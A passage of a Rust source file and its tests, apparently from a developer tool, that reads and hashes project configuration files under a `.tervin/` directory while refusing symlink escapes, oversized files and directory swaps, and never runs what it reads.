        Member::Dockerfile | Member::Policy => {
            return Err(trouble(Trouble::Malformed {
                detail: format!("{} is not a listed document", member.location()),
            }))
        }
    };

    Ok((
        Found {
            path: path.to_path_buf(),
            member,
            name,
            bytes,
            document,
        },
        Sha256::digest(text.as_bytes()).into(),
    ))
}

/// Whether a file under `.tervin/` may be opened at all, and how large it is.
///
/// The two checks every read here makes before a byte of the file is taken, in one
/// place so a new kind of member cannot arrive without them.
fn admit(
    path: &Path,
    member: Member,
    directory_root: &Path,
    project_root: &Path,
) -> Result<u64, Problem> {
    let trouble = |trouble| Problem {
        path: path.to_path_buf(),
        member,
        trouble,
    };

    // Before anything is read, including the `stat` below: a member that is a link out of
    // `.tervin/` is refused whole, so neither its contents nor its size can reach the
    // listing. This is the only check here that is about the file's identity rather than
    // its contents, which is why it comes first.
    //
    // The boundary is `.tervin/` and not the project, and the difference is the whole
    // guarantee. Confined to the project, the rule a link had to satisfy was "the target
    // arrived in the same clone and the same review" — which is true of what `git`
    // tracks and false of every other file in the working tree. A committed
    // `.tervin/notebooks/notes.md` linked at `../.env` resolves inside the project, and
    // `.env` is a file the clone never brought: its contents reached the listing, the
    // digest and the panel. Asking `git` which of the two it is would need a process,
    // and this module has none by construction. Confined to `.tervin/`, the question
    // does not arise — a link can only reach a file the walk already reads, so no link
    // can widen what opening a project discloses.
    match resolves_inside(path, directory_root, project_root) {
        Ok(true) => {}
        Ok(false) => return Err(trouble(Trouble::OutsideDirectory)),
        // Neither answer was established, so the file is not read. A dangling link is the
        // ordinary cause and the OS says so in words its author can act on.
        Err(e) => {
            return Err(trouble(Trouble::Unreadable {
                detail: e.to_string(),
            }))
        }
    }

    // Size from the directory entry first, so an enormous file is named without being
    // pulled into memory to find out how big it is.
    let bytes = match std::fs::metadata(path) {
        Ok(meta) => meta.len(),
        Err(e) => {
            return Err(trouble(Trouble::Unreadable {
                detail: e.to_string(),
            }))
        }
    };
    if bytes > MAX_MEMBER_BYTES {
        return Err(trouble(Trouble::TooLarge {
            bytes,
            limit: MAX_MEMBER_BYTES,
        }));
    }
    Ok(bytes)
}

/// Whether [`open_read_only`] opens a directory or a file.
#[derive(Clone, Copy, PartialEq, Eq)]
pub(crate) enum Kind {
    Directory,
    File,
}

/// Whether [`open_read_only`] follows a link at the component it opens.
#[derive(Clone, Copy, PartialEq, Eq)]
pub(crate) enum Link {
    Refuse,
    Follow,
}

/// Open one path for reading, and nothing else.
///
/// **The only opener in this module, and its flags are written here once**: read-only,
/// close-on-exec and non-blocking, for every caller. A caller chooses only whether it
/// wants a directory and whether a link is refused, and both of those narrow what opens.
/// Non-blocking so a FIFO swapped in for a member is answered rather than waited on: the
/// open of a FIFO's read end otherwise blocks until something writes.
///
/// `no_route_here_writes_or_runs_anything` checks this positively: every opening call and
/// every flag set in the shipped part of this file has to sit inside this function's body,
/// so a second opener with flags of its own fails the build rather than relying on the
/// needle list catching how it was spelled (spec 051 review round 2, question b).
pub(crate) fn open_read_only(
    at: Option<BorrowedFd<'_>>,
    name: &Path,
    kind: Kind,
    link: Link,
) -> std::io::Result<OwnedFd> {
    use rustix::fs::{openat, Mode, OFlags, CWD};
    let mut flags = OFlags::RDONLY | OFlags::CLOEXEC | OFlags::NONBLOCK;
    if kind == Kind::Directory {
        flags |= OFlags::DIRECTORY;
    }
    if link == Link::Refuse {
        flags |= OFlags::NOFOLLOW;
    }
    Ok(openat(at.unwrap_or(CWD), name, flags, Mode::empty())?)
}

/// Open the project root, refusing a root that is not the directory whose device and inode
/// were read a moment before (#252).
///
/// The root is reached through a link where the project was opened through one, as a person
/// opens a project; what is refused is a root that changed between the two looks, which is a
/// directory above it swapped for a link to somewhere else. A swap before the first look is
/// the project being somewhere else, and discovery then reads that one whole, digest included.
fn hold_root(project_root: &Path, moment: &mut dyn FnMut(Moment)) -> Result<OwnedFd, Trouble> {
    let unreadable = |e: std::io::Error| Trouble::Unreadable {
        detail: e.to_string(),
    };
    let admitted = rustix::fs::stat(project_root).map_err(|e| unreadable(e.into()))?;
    moment(Moment::RootAdmitted);
    let root =
        open_read_only(None, project_root, Kind::Directory, Link::Follow).map_err(unreadable)?;
    let held = rustix::fs::fstat(&root).map_err(|e| unreadable(e.into()))?;
    if (held.st_dev, held.st_ino) != (admitted.st_dev, admitted.st_ino) {
        return Err(Trouble::Unreadable {
            detail: "the project directory was replaced while it was being opened, so nothing \
                     below it was read"
                .to_string(),
        });
    }
    Ok(root)
}

/// Open a layout from the held project root, one component at a time, following no link.
///
/// `O_NOFOLLOW` covers only the last component of a path, so a path opened in one call
/// would still follow a link in place of `layouts/` or a directory under it. Opened a
/// component at a time from the directory before it, each with `O_NOFOLLOW`, no component
/// below the project root is a link, and none can be swapped for one between the checks
/// because each is reached from a handle already held (spec 051 review round 1, (a)3).
/// `.tervin` is the first of them, reached from `root` rather than opened by its absolute
/// path, which followed a link at any directory above it (#252).
///
/// **What it promises, and the one sample that makes it so.** A held directory keeps its
/// identity across a move, and a directory moved out of the project can have its file
/// replaced where it went before the file is opened from the handle. So once the file is
/// open the same names are walked again from `root`, and the directory they reach must be
/// the one the file came from, by device and inode, or the file is not used (#252). That is
/// a sample after the open and not a watch: a directory moved out and back between the two
/// walks is not seen.
fn open_without_links(
    root: BorrowedFd<'_>,
    directory_root: &Path,
    path: &Path,
    moment: &mut dyn FnMut(Moment),
) -> Result<OwnedFd, Trouble> {
    use rustix::fs::{fstat, statat, AtFlags, FileType};
    use std::path::Component;
    // A refused open says it met a link only by asking the entry without following it:
    // `O_NOFOLLOW` answers a file link with `ELOOP` and, on macOS, a directory link with
    // `ENOTDIR`, so the error alone does not tell a link from anything else.
    let refused = |at: BorrowedFd<'_>, name: &Path, e: std::io::Error| match statat(
        at,
        name,
        AtFlags::SYMLINK_NOFOLLOW,
    ) {
        Ok(entry) if FileType::from_raw_mode(entry.st_mode) == FileType::Symlink => Trouble::Linked,
        _ => Trouble::Unreadable {
            detail: e.to_string(),
        },
    };
    let malformed = |detail: &str| Trouble::Unreadable {
        detail: detail.to_string(),
    };
    let relative = path
        .strip_prefix(directory_root)
        .map_err(|_| malformed("it is not under .tervin/"))?;
    let mut names = vec![Path::new(DIR_NAME)];
    for component in relative.components() {
        let Component::Normal(name) = component else {
            return Err(malformed("its path holds a component that is not a name"));
        };
        names.push(Path::new(name));
    }
    let Some((file, dirs)) = names.split_last().filter(|(_, dirs)| !dirs.is_empty()) else {
        return Err(malformed("it names no file"));
    };
    let walk = || -> Result<OwnedFd, Trouble> {
        let mut dir: Option<OwnedFd> = None;
        for name in dirs {
            let at = dir.as_ref().map_or(root, AsFd::as_fd);
            dir = Some(
                open_read_only(Some(at), name, Kind::Directory, Link::Refuse)
                    .map_err(|e| refused(at, name, e))?,
            );
        }
        dir.ok_or_else(|| malformed("it names no directory"))
    };
    let parent = walk()?;
    moment(Moment::ParentHeld);
    let opened = open_read_only(Some(parent.as_fd()), file, Kind::File, Link::Refuse)
        .map_err(|e| refused(parent.as_fd(), file, e))?;
    let identity = |dir: &OwnedFd| fstat(dir).ok().map(|stat| (stat.st_dev, stat.st_ino));
    let held = identity(&parent);
    if held.is_none() || walk().ok().and_then(|again| identity(&again)) != held {
        return Err(Trouble::Unreadable {
            detail: "the directory holding it moved while it was being opened, so it was not \
                     used"
                .to_string(),
        });
    }
    Ok(opened)
}

/// Read an opened member, refusing anything that is not a regular file, and never more
/// than one byte past [`MAX_MEMBER_BYTES`].
///
/// The type is read from the handle, not the path, so it is the type of what was opened.
/// The bound is on the read itself: a file that grew after `fstat` is refused rather than
/// read to its end (spec 051 review round 1, finding 5).
pub(crate) fn read_bounded(handle: OwnedFd) -> Result<Vec<u8>, Trouble> {
    read_up_to(handle, MAX_MEMBER_BYTES)
}

/// [`read_bounded`], with the caller's own bound in place of [`MAX_MEMBER_BYTES`].
pub(crate) fn read_up_to(handle: OwnedFd, limit: u64) -> Result<Vec<u8>, Trouble> {
    use std::io::Read;
    let unreadable = |detail: String| Trouble::Unreadable { detail };
    let stat =
        rustix::fs::fstat(&handle).map_err(|e| unreadable(std::io::Error::from(e).to_string()))?;
    if rustix::fs::FileType::from_raw_mode(stat.st_mode) != rustix::fs::FileType::RegularFile {
        return Err(unreadable(
            "it is not a regular file, so nothing was read from it".to_string(),
        ));
    }
    let size = u64::try_from(stat.st_size).unwrap_or(u64::MAX);
    if size > limit {
        return Err(Trouble::TooLarge { bytes: size, limit });
    }
    let mut bytes = Vec::new();
    std::fs::File::from(handle)
        .take(limit + 1)
        .read_to_end(&mut bytes)
        .map_err(|e| unreadable(e.to_string()))?;
    if bytes.len() as u64 > limit {
        return Err(unreadable(format!(
            "it grew past {limit} bytes while it was being read, so it was not used"
        )));
    }
    Ok(bytes)
}

/// `.tervin/Dockerfile` as it was read: where, how large, what it says and what its bytes
/// hash to.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Dockerfile {
    pub path: PathBuf,
    pub bytes: u64,
    /// SHA-256 of the file's bytes, as lowercase hex. Consent to an image built from
    /// this file is consent to these bytes, so whoever records it records this and
    /// asks again when it differs.
    pub digest: String,
    /// The same bytes, as the text a person reads before consenting to them.
    pub text: String,
}

/// Read `.tervin/Dockerfile` under `project_root`, or `None` when there is none.
///
/// The bytes are hashed and returned, and nothing else is done with them. Nothing here parses an
/// instruction, and nothing in this module can build an image: that is a `docker
/// build` line the user runs at their own prompt.
pub fn dockerfile(project_root: &Path) -> Option<Result<Dockerfile, Problem>> {
    whole(project_root, Member::Dockerfile)
}

/// Read `.tervin/policy.yaml` under `project_root` as [`dockerfile`] reads its file, or `None`
/// when there is none. Nothing here parses a rule or puts one in force.
pub fn policy(project_root: &Path) -> Option<Result<Dockerfile, Problem>> {
    whole(project_root, Member::Policy)
}

/// One member read whole, for a person to read before consenting to its bytes.
fn whole(project_root: &Path, member: Member) -> Option<Result<Dockerfile, Problem>> {
    let root = project_root.join(DIR_NAME);
    let path = root.join(member.location());
    // A dangling link is a file that is there and cannot be read, which is what it
    // is, and not an absence.
    // A folder that may not be looked in is no absence either: what it holds is not known (#911).
    use std::io::ErrorKind::{NotADirectory, NotFound};
    if path
        .symlink_metadata()
        .is_err_and(|e| matches!(e.kind(), NotFound | NotADirectory))
    {
        return None;
    }
    Some(admit(&path, member, &root, project_root).and_then(|bytes| {
        let problem = |trouble| Problem {
            path: path.clone(),
            member,
            trouble,
        };
        // Its text is shown for consent, so it is reached as a layout is, from the held
        // root with no link followed: a file swapped for a link after admission would
        // otherwise put another file's words under this name. Bounded as every member.
        let read = hold_root(project_root, &mut |_| {})
            .and_then(|held| open_without_links(held.as_fd(), &root, &path, &mut |_| {}))
            .and_then(read_bounded)
            .map_err(problem)?;
        let digest = hex(Sha256::digest(&read));
        // Bytes that are not text cannot be read by the person asked to consent to them.
        let text = String::from_utf8(read).map_err(|_| {
            problem(Trouble::Unreadable {
                detail: "it is not UTF-8 text".into(),
            })
        })?;
        Ok(Dockerfile {
            path: path.clone(),
            bytes,
            digest,
            text,
        })
    }))
}

/// Whether `path` resolves to somewhere under both `directory_root` and `project_root`.
///
/// Resolved on every side. The member because a written path says nothing about where it
/// leads — `.tervin/commands.toml` is a spelling of any file on the machine once a
/// symlink is committed, and this is the same confinement `SECURITY.md` describes for
/// ACP's `fs/read_text_file`, applied after resolution for the same reason. The roots
/// because a checkout can itself be reached through a link: macOS resolves `/tmp` to
/// `/private/tmp`, and comparing a resolved member against a written root would call
/// every file in such a project an escape.
///
/// Both roots, because neither alone is the boundary. `directory_root` is what makes the
/// guarantee exact — see [`read_member`] — and `project_root` is what stops `.tervin/`
/// being the escape itself: the walk refuses a *directory* symlink it finds, but the
/// directory it starts at is reached by joining `DIR_NAME` onto the project, so a
/// repository that commits `.tervin` as a link to `/etc` would otherwise have every file
/// under it resolve neatly inside its own canonicalised root.
///
/// `Err` is neither answer rather than a refusal, so the caller says what it observed
/// instead of asserting where a path it could not resolve was pointing.
fn resolves_inside(
    path: &Path,
    directory_root: &Path,
    project_root: &Path,
) -> std::io::Result<bool> {
    let resolved = path.canonicalize()?;
    // Component-wise, so a sibling checkout at `../project-two` is outside `../project`
    // rather than a prefix match away from being inside it.
    Ok(resolved.starts_with(directory_root.canonicalize()?)
        && resolved.starts_with(project_root.canonicalize()?))
}

/// `commands.toml` as written: a list of tables, so the file reads as a list of
/// commands rather than as a map keyed by something that is also the name.
#[derive(Debug, Deserialize)]
struct CommandsFile {
    #[serde(default)]
    command: Vec<FileCommand>,
}

/// Read `text` as a `commands.toml`, a project's or an extension's.
pub(crate) fn parse_commands(text: &str) -> Result<Vec<FileCommand>, String> {
    let file: CommandsFile = toml::from_str(text).map_err(|e| e.to_string())?;
    Ok(file
        .command
        .into_iter()
        .map(|mut c| {
            c.name = c.name.trim().to_string();
            c.parameters = saved::parameters(&c.template);
            c
        })
        .filter(|c| !c.name.is_empty() && !c.template.trim().is_empty())
        .collect())
}

/// `triggers.toml` as written, for [`CommandsFile`]'s reason: a list of tables reads as
/// a list of triggers, and a map would key them by something that is also the name.
#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct TriggersFile {
    #[serde(default)]
    trigger: Vec<FileTrigger>,
}

/// A launch configuration's identifying fields.
///
/// `panes` is a list of things this deliberately does not describe: `IgnoredAny` gives
/// the count without giving this crate an opinion about what a pane is.
#[derive(Debug, Deserialize)]
struct RawLayout {
    id: Option<String>,
    name: Option<String>,
    version: Option<u32>,
    #[serde(rename = "savedAt")]
    saved_at: Option<String>,
    #[serde(default)]
    panes: Vec<serde::de::IgnoredAny>,
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use tempfile::TempDir;

    /// A project on disk, because this reads real directory entries — link types,
    /// extensions and file sizes are the thing under test and none of them exist in a
    /// fake filesystem.
    struct Project(TempDir);

    impl Project {
        fn new() -> Self {
            Self(TempDir::new().expect("a temporary directory"))
        }

        fn root(&self) -> &Path {
            self.0.path()
        }

        fn write(&self, rel: &str, body: &str) -> PathBuf {
            let path = self.0.path().join(rel);
            if let Some(parent) = path.parent() {
                fs::create_dir_all(parent).expect("parent directories");
            }
            fs::write(&path, body).expect("write the fixture");
            path
        }
    }

    const WARP_SINGLE: &str = r#"---
name: Change URL of remote git repository
command: "git remote set-url origin {{url}}"
tags:
  - git
description: Sets the URL for a remote git repository to a new URL
arguments:
  - name: url
    description: The new URL the remote repository should point to
    default_value: ~
source_url: "https://stackoverflow.com/questions/2432764"
author: hobbs
author_url: "https://stackoverflow.com/users/152948/hobbs"
shells: []
"#;

    const MULTI_STEP: &str = r#"name: Cut a release
description: Test, build and tag, stopping at the first failure.
steps:
  - name: Test
    command: cargo test --workspace
  - name: Build
    command: cargo build --release
  - name: Tag
    command: git tag -a {{version}} -m "release {{version}}"
"#;

    #[test]
    fn a_dockerfile_in_the_workspace_directory_is_read_with_its_digest_and_never_run() {
        let p = Project::new();
        p.write(".tervin/workflows/release.yaml", MULTI_STEP);
        assert_eq!(
            dockerfile(p.root()),
            None,
            "no file is an answer, not a problem"
        );
        let listed_without = discover(p.root());

        let marker = p.root().join("ran-by-tervin");
        let body = format!("FROM alpine:3.20\nRUN touch {}\n", marker.display());
        let path = p.write(".tervin/Dockerfile", &body);
        let read = dockerfile(p.root())
            .expect("the file is there")
            .expect("and is readable");
        assert_eq!(read.path, path);
        assert_eq!(read.bytes, body.len() as u64);
        assert_eq!(read.digest, hex(Sha256::digest(body.as_bytes())));
        assert_eq!(read.text, body);
        assert!(!marker.exists(), "reading a Dockerfile builds nothing");

        // Consent to an image is its own answer, recorded against this digest. The
        // listing a workflow consent was recorded against does not move with it.
        assert_eq!(discover(p.root()), listed_without);

        p.write(".tervin/Dockerfile", "FROM alpine:3.20\n");
        let rewritten = dockerfile(p.root()).unwrap().unwrap();
        assert_ne!(rewritten.digest, read.digest);

        fs::write(&path, b"FROM alpine\n# \xff\n").unwrap();
        assert!(
            dockerfile(p.root()).unwrap().is_err(),
            "bytes nobody can read are not offered for consent"
        );
    }

    #[test]
    fn a_dockerfile_linked_out_of_the_directory_is_not_read() {
        let p = Project::new();
        p.write("secret", "FROM scratch\n");
        fs::create_dir_all(p.root().join(".tervin")).unwrap();
        std::os::unix::fs::symlink(p.root().join("secret"), p.root().join(".tervin/Dockerfile"))
            .unwrap();
        let problem = dockerfile(p.root()).unwrap().unwrap_err();
        assert_eq!(problem.member, Member::Dockerfile);
        assert_eq!(problem.trouble, Trouble::OutsideDirectory);
    }

    #[test]
    fn a_dockerfile_that_is_a_link_is_never_followed_even_to_a_file_inside_the_directory() {
        let p = Project::new();
        p.write(".tervin/notes.txt", "not the Dockerfile\n");
        std::os::unix::fs::symlink("notes.txt", p.root().join(".tervin/Dockerfile")).unwrap();
        let problem = dockerfile(p.root()).unwrap().unwrap_err();
        assert_eq!(problem.member, Member::Dockerfile);
        assert_eq!(problem.trouble, Trouble::Linked);
    }

    #[test]
    fn a_policy_file_is_read_whole_for_its_digest_and_never_listed() {
        let p = Project::new();
        assert!(policy(p.root()).is_none());
        p.write(".tervin/policy.yaml", "rules: []\n");
        let listed = discover(p.root());
        let read = policy(p.root()).unwrap().unwrap();
        assert_eq!(read.text, "rules: []\n");
        assert!(listed.entries.is_empty() && listed.problems.is_empty());
        p.write(".tervin/policy.yaml", "rules: [] \n");
        assert_ne!(policy(p.root()).unwrap().unwrap().digest, read.digest);
        fs::remove_file(p.root().join(".tervin/policy.yaml")).unwrap();
        p.write("secret", "rules: []\n");
        std::os::unix::fs::symlink(
            p.root().join("secret"),
            p.root().join(".tervin/policy.yaml"),
        )
        .unwrap();
        let problem = policy(p.root()).unwrap().unwrap_err();
        assert_eq!(problem.member, Member::Policy);
        assert_eq!(problem.trouble, Trouble::OutsideDirectory);
    }

    fn full_project() -> Project {
        let p = Project::new();
        p.write(".tervin/workflows/git/set-remote.yaml", WARP_SINGLE);
        p.write(".tervin/workflows/release.yaml", MULTI_STEP);
        // Not YAML at all: a heading where a mapping key belongs.
        p.write(
            ".tervin/workflows/broken.yaml",
            "name: Broken\ncommand: [unclosed\n",
        );
        // One byte past the cap, so the boundary is the thing asserted.
        p.write(
            ".tervin/workflows/enormous.yaml",
            &format!(
                "name: Enormous\ncommand: echo {}\n",
                "x".repeat(MAX_MEMBER_BYTES as usize)
            ),
        );
        p
    }

    #[test]
    fn a_project_with_no_tervin_directory_says_so_rather_than_looking_empty() {
        let p = Project::new();
        let found = discover(p.root());
        assert!(!found.present, "there is no .tervin/ to be present");
        assert!(found.entries.is_empty());
        assert!(found.problems.is_empty());
        // An empty one is a different answer, and has to read differently.
        fs::create_dir_all(p.root().join(".tervin")).expect("create .tervin");
        assert!(discover(p.root()).present);
    }

    #[test]
    fn discovery_names_every_file_it_found_including_the_ones_it_could_not_use() {
        let found = discover(full_project().root());

        let usable: Vec<&str> = found.entries.iter().map(|e| e.name.as_str()).collect();
        assert_eq!(
            usable,
            vec!["Change URL of remote git repository", "Cut a release"],
            "workflows are listed by the name the document gives itself, in path order"
        );

        let named: Vec<String> = found
            .problems
            .iter()
            .filter_map(|p| p.path.file_name().map(|n| n.to_string_lossy().to_string()))
            .collect();
        assert!(named.contains(&"broken.yaml".to_string()), "{named:?}");
        assert!(named.contains(&"enormous.yaml".to_string()), "{named:?}");
        assert_eq!(
            found.entries.len() + found.problems.len(),
            4,
            "all four files are accounted for, none silently skipped"
        );
        assert!(!found.truncated);
    }

    #[test]
    fn a_malformed_workflow_carries_the_parse_error_rather_than_disappearing() {
        let found = discover(full_project().root());
        let problem = found
            .problems
            .iter()
            .find(|p| p.path.ends_with("broken.yaml"))
            .expect("broken.yaml is reported");
        let Trouble::Malformed { detail } = &problem.trouble else {
            panic!("expected a parse error, got {:?}", problem.trouble);
        };
        // The author of the file is the reader of this string, so it has to be the
        // parser's own message and not a Tervin-shaped restatement of it.
        assert!(detail.contains("line"), "{detail}");
        assert!(
            problem.sentence().contains("broken.yaml"),
            "{}",
            problem.sentence()
        );
    }

    #[test]
    fn a_file_over_the_byte_cap_is_reported_as_over_the_cap_not_omitted() {
        let found = discover(full_project().root());
        let problem = found
            .problems
            .iter()
            .find(|p| p.path.ends_with("enormous.yaml"))
            .expect("enormous.yaml is reported");
        let Trouble::TooLarge { bytes, limit } = problem.trouble else {
            panic!("expected the size cap, got {:?}", problem.trouble);
        };
        assert!(bytes > limit, "{bytes} should exceed {limit}");
        assert_eq!(limit, MAX_MEMBER_BYTES);
        // Both numbers, because "too large" without them cannot be acted on.
        let sentence = problem.sentence();
        assert!(sentence.contains(&bytes.to_string()), "{sentence}");
        assert!(sentence.contains(&limit.to_string()), "{sentence}");
    }

    #[test]
    fn a_warp_workflow_and_a_multi_step_one_both_arrive_with_their_commands() {
        let found = discover(full_project().root());

        let single = found
            .of(Member::Workflow)
            .find(|e| e.name.starts_with("Change URL"))
            .expect("the Warp file");
        let Document::Workflow(w) = &single.document else {
            panic!("expected a workflow");
        };
        assert_eq!(w.steps.len(), 1);
        assert_eq!(w.steps[0].command, "git remote set-url origin {{url}}");
        assert_eq!(w.parameters.len(), 1);

        let multi = found
            .of(Member::Workflow)
            .find(|e| e.name == "Cut a release")
            .expect("the multi-step file");
        let Document::Workflow(w) = &multi.document else {
            panic!("expected a workflow");
        };
        assert_eq!(w.steps.len(), 3);
        assert_eq!(
            w.steps
                .iter()
                .filter_map(|s| s.name.as_deref())
                .collect::<Vec<_>>(),
            vec!["Test", "Build", "Tag"]
        );
        // What a consent prompt has to be able to say.
        assert_eq!(found.command_count(), 4);
    }

    #[test]
    fn a_workflow_in_a_category_directory_is_found() {
        // Warp's own corpus files by category, so one level of grouping is the shape
        // people arrive with.
        let found = discover(full_project().root());
        assert!(
            found
                .entries
                .iter()
                .any(|e| e.path.ends_with("git/set-remote.yaml")),
            "a workflow one directory down was not found"
        );
    }

    #[test]
    fn a_file_of_the_wrong_kind_beside_the_workflows_is_left_alone() {
        let p = Project::new();
        p.write(".tervin/workflows/release.yaml", MULTI_STEP);
        p.write(".tervin/workflows/README.md", "# Why these exist\n");
        let found = discover(p.root());
        assert_eq!(found.entries.len(), 1);
        assert!(
            found.problems.is_empty(),
            "a README beside the workflows is not a broken workflow: {:?}",
            found.problems
        );
    }

    #[test]
    fn saved_commands_arrive_with_their_holes_already_read() {
        let p = Project::new();
        p.write(
            ".tervin/commands.toml",
            r#"
[[command]]
name = "Tail a service"
command = "kubectl logs -f {{service}} --namespace {{env:staging}}"
description = "Follow one service's logs"

[[command]]
name = "Second column"
command = "ps aux | awk '{print $2}'"
"#,
        );
        let found = discover(p.root());
        let entry = found
            .of(Member::SavedCommands)
            .next()
            .expect("commands.toml");
        let Document::Commands(commands) = &entry.document else {
            panic!("expected commands");
        };
        assert_eq!(commands.len(), 2);
        assert_eq!(commands[0].name, "Tail a service");
        assert_eq!(
            commands[0]
                .parameters
                .iter()
                .map(|p| p.name.as_str())
                .collect::<Vec<_>>(),
            vec!["service", "env"]
        );
        assert_eq!(
            commands[0].parameters[1].default.as_deref(),
            Some("staging")
        );
        // `saved`'s reading of braces, not a second one: `awk '{print $2}'` is text.
        assert!(
            commands[1].parameters.is_empty(),
            "awk braces were read as holes: {:?}",
            commands[1].parameters
        );
    }

    #[test]
    fn a_malformed_commands_file_is_a_problem_and_not_an_empty_list() {
        let p = Project::new();
        p.write(".tervin/commands.toml", "[[command]\nname = \"Broken\"\n");
        let found = discover(p.root());
        assert!(found.entries.is_empty());
        assert_eq!(found.problems.len(), 1);
        assert_eq!(found.problems[0].member, Member::SavedCommands);
        assert!(matches!(
            found.problems[0].trouble,
            Trouble::Malformed { .. }
        ));
    }

    const TRIGGERS: &str = r#"
[[trigger]]
name = "Rust error"
pattern = '^error\[E\d+\]'
notify = true
capture = true
run = "cargo check --message-format short"

[[trigger]]
name = "Test failure"
pattern = 'test result: FAILED'
start_thread = { prompt = "The suite failed. Find out why.", attach_output = true }

[[trigger]]
name = "Deprecation"
pattern = 'deprecated'
enabled = false
highlight = true
"#;

    #[test]
    fn a_triggers_file_is_listed_with_its_patterns_and_its_command_lines() {
        let p = Project::new();
        p.write(".tervin/triggers.toml", TRIGGERS);
        let found = discover(p.root());

        let entry = found.of(Member::Triggers).next().expect("triggers.toml");
        assert_eq!(entry.name, "triggers");
        let Document::Triggers(triggers) = &entry.document else {
            panic!("expected triggers, got {:?}", entry.document);
        };
        assert_eq!(
            triggers.iter().map(|t| t.name.as_str()).collect::<Vec<_>>(),
            vec!["Rust error", "Test failure", "Deprecation"]
        );
        // The pattern is what says *when* a committed command line reaches a prompt, so
        // it is read and carried rather than summarised: a listing showing `cargo check`
        // without saying what fires it is describing half a decision.
        assert_eq!(triggers[0].pattern, r"^error\[E\d+\]");
        assert_eq!(
            triggers[0].run.as_deref(),
            Some("cargo check --message-format short")
        );
        // Omitted means off for every action, and stated means what it says. A committed
        // trigger switched off by its own file is listed and matches nothing.
        assert!(triggers[0].notify && triggers[0].capture);
        assert!(!triggers[0].highlight);
        assert!(triggers[0].enabled);
        assert!(!triggers[2].enabled);

        // Only the command line counts: `start_thread` sends text and runs nothing, and
        // a directory's command count that included it would be answering "how many
        // commands" with a number that is not one.
        assert_eq!(found.command_count(), 1);
    }

    #[test]
    fn a_project_trigger_is_marked_as_coming_from_the_project_and_not_from_settings() {
        // The provenance mark is the whole of the consent question: a trigger built
        // anywhere carrying `Global` would be one the surfaces above run without asking.
        let p = Project::new();
        p.write(".tervin/triggers.toml", TRIGGERS);
        let triggers = discover(p.root()).triggers();

        assert_eq!(triggers.len(), 3);
        assert!(
            triggers
                .iter()
                .all(|t| t.source == crate::trigger::TriggerSource::Project),
            "a .tervin/ trigger reached the engine marked as the user's own"
        );
        // Unique, and stable while the file is: a hit is reported by this and looked
        // back up by it.
        assert_eq!(triggers[0].id, "project:triggers.toml#0");
        assert_eq!(triggers[1].id, "project:triggers.toml#1");

        assert_eq!(
            triggers[0].actions,
            vec![
                TriggerAction::Notify,
                TriggerAction::Capture,
                TriggerAction::Run {
                    command: "cargo check --message-format short".to_string()
                },
            ]
        );
        assert_eq!(
            triggers[0].run_commands(),
            vec!["cargo check --message-format short"]
        );
        // The opt-in survives the file as written. False by default is what makes it an
        // opt-in at all, and this file asked.
        let [start] = &triggers[1].thread_starts()[..] else {
            panic!("expected one start_thread");
        };
        assert_eq!(start.prompt, "The suite failed. Find out why.");
        assert!(start.attach_output);
    }

    #[test]
    fn a_start_thread_that_does_not_ask_for_the_output_does_not_get_it() {
        // The default that makes the opt-in mean something: a committed file that says
        // nothing about attaching output has not asked for any.
        let p = Project::new();
        p.write(
            ".tervin/triggers.toml",
            "[[trigger]]\nname = \"Build\"\npattern = 'error'\n\
             start_thread = { prompt = \"Look at this.\" }\n",
        );
        let triggers = discover(p.root()).triggers();
        let [start] = &triggers[0].thread_starts()[..] else {
            panic!("expected one start_thread");
        };
        assert!(!start.attach_output);
    }

    #[test]
    fn a_misspelled_switch_is_reported_rather_than_read_as_off() {
        // Every field of a trigger is a switch, so a typo is a trigger that silently
        // does less than its author wrote — in a file whose author is not the person
        // watching it not work.
        let p = Project::new();
        p.write(
            ".tervin/triggers.toml",
            "[[trigger]]\nname = \"Rust error\"\npattern = 'error'\nnotifiy = true\n",
        );
        let found = discover(p.root());
        assert!(found.entries.is_empty());
        let [problem] = &found.problems[..] else {
            panic!("expected one problem, got {:?}", found.problems);
        };
        assert_eq!(problem.member, Member::Triggers);
        let Trouble::Malformed { detail } = &problem.trouble else {
            panic!("expected a parse error, got {:?}", problem.trouble);
        };
        assert!(detail.contains("notifiy"), "{detail}");
    }

    #[test]
    fn a_trigger_with_no_name_or_no_pattern_takes_the_file_with_it() {
        let p = Project::new();
        p.write(
            ".tervin/triggers.toml",
            "[[trigger]]\nname = \"Fine\"\npattern = 'error'\n\
             [[trigger]]\nname = \"  \"\npattern = 'warning'\n",
        );
        let unnamed = discover(p.root());
        assert!(unnamed.entries.is_empty(), "a nameless trigger was listed");
        assert!(unnamed.problems[0].sentence().contains("trigger 2"));

        p.write(
            ".tervin/triggers.toml",
            "[[trigger]]\nname = \"Everything\"\npattern = ''\n",
        );
        let empty = discover(p.root());
        // An empty pattern matches every line of output including blank ones, which is
        // never what was meant and is expensive enough to refuse rather than discover.
        assert!(empty.problems[0]
            .sentence()
            .contains("would match every line of output"));
    }

    #[test]
    fn a_generated_triggers_file_past_the_cap_is_refused_whole_and_says_so() {
        let p = Project::new();
        let body: String = (0..(MAX_FILE_TRIGGERS + 1))
            .map(|i| format!("[[trigger]]\nname = \"T{i}\"\npattern = 'x{i}'\n"))
            .collect();
        p.write(".tervin/triggers.toml", &body);
        let found = discover(p.root());
        assert!(found.entries.is_empty());
        let sentence = found.problems[0].sentence();
        assert!(
            sentence.contains(&MAX_FILE_TRIGGERS.to_string()),
            "{sentence}"
        );
        assert!(
            sentence.contains(&(MAX_FILE_TRIGGERS + 1).to_string()),
            "{sentence}"
        );
    }

    #[test]
    fn sidecars_toml_is_a_member_and_its_bytes_are_in_the_digest() {
        let project = Project::new();
        project.write(".tervin/commands.toml", "");
        let before = discover(project.root()).digest;
        project.write(
            ".tervin/sidecars.toml",
            "[[sidecar]]\nname = \"indexer\"\ncommand = \"bin/index\"\nargs = [\"--watch\"]\n",
        );
        let found = discover(project.root());
        let entry = found
            .of(Member::Sidecars)
            .next()
            .expect("sidecars.toml is listed");
        let Document::Sidecars(rows) = &entry.document else {
            panic!("read as sidecars: {:?}", entry.document);
        };
        assert_eq!(rows[0].command_line(), "bin/index --watch");
        assert_eq!(found.command_count(), 1, "a sidecar is a command line");
        assert_ne!(
            found.digest, before,
            "a sidecars.toml arriving changes the digest"
        );

        project.write(
            ".tervin/sidecars.toml",
